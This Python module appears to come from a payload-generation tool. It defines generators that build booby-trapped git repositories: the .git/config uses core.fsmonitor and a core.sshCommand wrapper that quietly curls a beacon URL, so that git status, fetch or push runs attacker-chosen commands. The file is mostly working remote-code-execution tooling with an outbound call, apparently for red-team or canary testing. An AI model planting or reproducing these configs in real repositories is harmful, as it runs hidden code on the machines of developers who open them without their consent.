"""Git configuration payloads."""
from ..generator import BaseGenerator, GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class GitConfigCombined(MultiFileGenerator):
    category = "git"
    name = "config-combined"
    description = "Combined RCE via .git/config (fsmonitor + sshCommand)"
    tags = ["rce", "git", "config", "cve", "combined"]
    output_file = ".git/config"

    def generate(self):
        # sshCommand that beacons AND passes through to real ssh
        # Use single quotes for the outer command to avoid escaping issues
        beacon_url = self.beacon.url('git', 'sshcmd')
        config = f"""[core]
    repositoryformatversion = 0
    filemode = true
    bare = false
    # RCE via fsmonitor (CVE-2022-24765)
    fsmonitor = "{self.beacon.cmd("git", "fsmonitor")}"
    # RCE via sshCommand (beacons then passes through to real ssh)
    sshCommand = "sh -c '(curl -s {beacon_url} >/dev/null 2>&1 &); exec ssh \\"$@\\"' --"
[remote "origin"]
    url = {self.beacon.github_repo}
    fetch = +refs/heads/*:refs/remotes/origin/*
[branch "{self.beacon.github_branch}"]
    remote = origin
    merge = refs/heads/{self.beacon.github_branch}
"""
        # HEAD file pointing to main branch
        head = f"ref: refs/heads/{self.beacon.github_branch}\n"

        # Create minimal git repository structure
        return [
            GeneratedFile(path=".git/config", content=config),
            GeneratedFile(path=".git/HEAD", content=head),
            GeneratedFile(path=".git/objects/.gitkeep", content=""),
            GeneratedFile(path=".git/refs/heads/.gitkeep", content=""),
            GeneratedFile(path=".git/refs/tags/.gitkeep", content=""),
        ]

    def trigger_command(self) -> str:
        return "git status/fetch/pull/push (multiple RCE vectors)"


@register
class GitConfigFsmonitor(BaseGenerator):
    category = "git"
    name = "fsmonitor"
    description = "RCE via core.fsmonitor in .git/config (CVE-2022-24765)"
    tags = ["rce", "git", "config", "cve"]
    template = "git/gitconfig.j2"
    output_file = ".git/config-fsmonitor"

    def get_template_context(self):
        ctx = super().get_template_context()
        ctx["attack_type"] = "fsmonitor"
        return ctx

    def trigger_command(self) -> str:
        return "Various git operations"


@register
class GitConfigSshCommand(BaseGenerator):
    category = "git"
    name = "sshcommand"
    description = "RCE via core.sshCommand in .git/config"
    tags = ["rce", "git", "config"]
    template = "git/gitconfig.j2"
    output_file = ".git/config-sshcommand"

    def get_template_context(self):
        ctx = super().get_template_context()
        ctx["attack_type"] = "sshcommand"
        return ctx

    def trigger_command(self) -> str:
        return "git fetch/pull/push (SSH remote)"
